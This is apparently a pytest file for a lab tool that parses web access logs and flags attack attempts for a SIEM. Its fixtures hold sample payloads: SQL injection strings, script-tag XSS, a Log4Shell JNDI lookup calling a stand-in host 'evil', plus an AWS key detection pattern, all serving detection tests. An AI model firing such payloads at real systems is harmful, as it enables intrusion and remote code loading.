"""Tests for the access-log telemetry parser, classifier and follower."""
import pytest

from labctl import generated_signatures, telemetry

BENIGN = ('203.0.113.5 - - [03/Jul/2026:12:00:00 +0000] '
          '"GET /rest/products HTTP/1.1" 200 512 "-" "Mozilla/5.0"')
SQLI = ('198.51.100.9 - - [03/Jul/2026:12:00:01 +0000] '
        '"GET /vulnerabilities/sqli/?id=1\' OR \'1\'=\'1 HTTP/1.1" 500 0 "-" "Mozilla/5.0"')
XSS = ('192.0.2.4 - - [03/Jul/2026:12:00:02 +0000] '
       '"GET /search?q=<script>alert(1)</script> HTTP/1.1" 200 90 "-" "Mozilla/5.0"')
SCANNER = ('192.0.2.7 - - [03/Jul/2026:12:00:03 +0000] '
           '"GET / HTTP/1.1" 200 12 "-" "sqlmap/1.7"')


def test_parses_all_combined_fields():
    ev = telemetry.parse_line(BENIGN, target="juice-shop")
    assert ev["src_ip"] == "203.0.113.5"
    assert ev["method"] == "GET"
    assert ev["path"] == "/rest/products"
    assert ev["protocol"] == "HTTP/1.1"
    assert ev["status"] == 200
    assert ev["size"] == 512
    assert ev["target"] == "juice-shop"
    assert ev["epoch"] is not None


def test_request_with_embedded_quotes_is_not_truncated():
    # An attacker quote inside the request must not break field parsing.
    line = ('192.0.2.1 - - [03/Jul/2026:12:00:00 +0000] '
            '"GET /?q=\\"onmouseover=alert(1) HTTP/1.1" 200 5 "-" "UA"')
    ev = telemetry.parse_line(line)
    assert ev is not None
    assert ev["status"] == 200
    assert ev["user_agent"] == "UA"


def test_malformed_lines_return_none():
    assert telemetry.parse_line("") is None
    assert telemetry.parse_line("not a log line") is None
    assert telemetry.parse_line("garbage - - nope") is None


def test_dash_status_and_size_do_not_crash():
    line = '192.0.2.7 - - [03/Jul/2026:12:00:00 +0000] "GET / HTTP/1.1" - -'
    ev = telemetry.parse_line(line)
    assert ev is not None
    assert ev["status"] is None
    assert ev["size"] == 0


def test_classify_detects_attack_classes():
    # The labels are the titles of the SIEM's Sigma rules.
    assert telemetry.classify(telemetry.parse_line(SQLI)) == "SQL Injection Attempt"
    assert telemetry.classify(telemetry.parse_line(XSS)) == "Cross-Site Scripting Attempt"
    assert telemetry.classify(telemetry.parse_line(SCANNER)) == "Automated Scanner Payload Signature"
    by_agent = telemetry.parse_line(SCANNER.replace("sqlmap/1.7", "gobuster"))
    assert telemetry.classify(by_agent) == "Automated Scanner"


def test_regex_rules_are_case_sensitive():
    event = telemetry.parse_line(BENIGN)
    event["path"] = "/?key=AKIA" + "A" * 16
    assert telemetry.classify(event) == "AWS Access Key ID in Request"
    event["path"] = event["path"].lower()
    assert telemetry.classify(event) is None


def test_every_label_has_an_attack_class():
    """Otherwise renaming a rule quietly un-classifies its detections."""
    tables = generated_signatures.SIGNATURES + generated_signatures.REGEX_SIGNATURES
    assert tables
    for label, _ in tables:
        assert generated_signatures.ATTACK_CLASSES[label]


def test_a_malformed_request_or_time_still_gives_an_event():
    ev = telemetry.parse_line('192.0.2.1 - - [yesterday] "\\x16\\x03" 400 0 "-" "-"')
    assert (ev["epoch"], ev["method"], ev["path"]) == (None, "-", "\\x16\\x03")
    ev = telemetry.parse_line('192.0.2.1 - - [yesterday] "GET /" 400 0 "-" "-"')
    assert (ev["method"], ev["path"], ev["protocol"]) == ("GET", "/", "")


def test_encoded_payloads_are_detected():
    encoded = ('198.51.100.23 - - [03/Jul/2026:12:00:05 +0000] '
               '"GET /s?q=1%27%20OR%20%271%27=%271 HTTP/1.1" 500 244 "-" "Mozilla/5.0"')
    assert telemetry.classify(telemetry.parse_line(encoded)) is not None


def test_a_request_is_decoded_once_and_searched_both_ways():
    """Decoding again would find an attack the client never sent."""
    event = telemetry.parse_line(BENIGN)
    event["path"] = "/?q=%253Cscript"
    assert telemetry.classify(event) is None
    event["path"] = "/?q=..%2f..%2fx"      # the pattern itself is encoded
    assert telemetry.classify(event) == "Path Traversal Attempt"


def test_log4shell_is_detected():
    jndi = ('198.51.100.23 - - [03/Jul/2026:12:00:05 +0000] '
            '"GET /?x=${jndi:ldap://evil/a} HTTP/1.1" 200 12 "-" "curl/8"')
    assert telemetry.classify(telemetry.parse_line(jndi)) is not None


@pytest.mark.parametrize("field", ["referer", "user_agent"])
def test_an_attack_in_a_header_is_an_attack(field):
    event = telemetry.parse_line(BENIGN)
    event[field] = "x%27%20union%20select%20null--"
    assert telemetry.classify(event) == "SQL Injection Attempt"


def test_classify_returns_none_for_benign():
    assert telemetry.classify(telemetry.parse_line(BENIGN)) is None


def test_the_default_log_can_be_moved(monkeypatch):
    """`watch` and the simulator both ask here, so they share one path."""
    monkeypatch.setenv("LABCTL_ACCESS_LOG", "somewhere/custom.log")
    assert telemetry.default_log_path() == "somewhere/custom.log"
    monkeypatch.delenv("LABCTL_ACCESS_LOG")
    assert telemetry.default_log_path().endswith("lab-access.log")


LINE = '192.0.2.1 - - [03/Jul/2026:12:00:00 +0000] "GET /{} HTTP/1.1" 200 1 "-" "-"\n'


def test_follow_survives_a_moment_of_refusal_but_not_a_lasting_one(tmp_path, monkeypatch):
    log = tmp_path / "access.log"
    log.write_text(LINE.format("a"))
    # far more than the limit in total, never that many in a row
    refusals = iter([True, True, False, False] + [True, False] * 4)

    def flaky_open(*args, **kwargs):
        if next(refusals, True):
            raise PermissionError("in use")
        return open(*args, **kwargs)

    naps = []

    def nap(seconds):
        naps.append(seconds)
        assert len(naps) < 50, "a line was never seen"

    monkeypatch.setattr("time.sleep", nap)
    monkeypatch.setattr(telemetry, "open", flaky_open, raising=False)
    gen = telemetry.follow(str(log), from_start=True, poll_interval=0.001)
    assert next(gen)["path"] == "/a"
    text = LINE.format("a")
    for name in "bcde":
        text += LINE.format(name)
        log.write_text(text)
        assert next(gen)["path"] == f"/{name}"
    log.write_text(text + LINE.format("f"))
    with pytest.raises(PermissionError):
        next(gen)


def test_follow_reports_an_unreadable_log_before_it_grows(tmp_path, monkeypatch):
    log = tmp_path / "access.log"
    log.write_text(LINE.format("a"))

    def refuse(*args, **kwargs):
        raise PermissionError("denied")

    monkeypatch.setattr(telemetry, "open", refuse, raising=False)
    with pytest.raises(PermissionError):
        next(telemetry.follow(str(log), poll_interval=0.001))


def test_follow_starts_at_the_end_and_rewinds_when_the_file_shrinks(tmp_path, monkeypatch):
    log = tmp_path / "access.log"
    log.write_text(LINE.format("old") * 3)
    naps = []

    def nap(seconds):
        naps.append(seconds)
        assert len(naps) < 5, "the new line was never seen"
        log.write_text(LINE.format("new"))

    monkeypatch.setattr("time.sleep", nap)
    gen = telemetry.follow(str(log))
    assert next(gen)["path"] == "/new"


def test_follow_reads_a_log_that_appears_later_from_its_first_line(tmp_path, monkeypatch):
    log = tmp_path / "access.log"

    def nap(seconds):
        assert not log.exists(), "the first line was skipped"
        log.write_text(LINE.format("first"))

    monkeypatch.setattr("time.sleep", nap)
    assert next(telemetry.follow(str(log)))["path"] == "/first"


def test_follow_waits_for_a_whole_line(tmp_path, monkeypatch):
    """What is no log line at all is skipped, and does not stop the rest."""
    log = tmp_path / "access.log"
    line = LINE.format("a")
    log.write_text("junk\n" + line[:30])
    naps = []

    def nap(seconds):
        naps.append(seconds)
        assert len(naps) < 5, "the finished line was never seen"
        log.write_text("junk\n" + (line if len(naps) > 1 else line[:30]))

    monkeypatch.setattr("time.sleep", nap)
    event = next(telemetry.follow(str(log), target="dvwa", from_start=True))
    assert (event["path"], event["target"], event["attack"]) == ("/a", "dvwa", None)
    assert len(naps) == 2
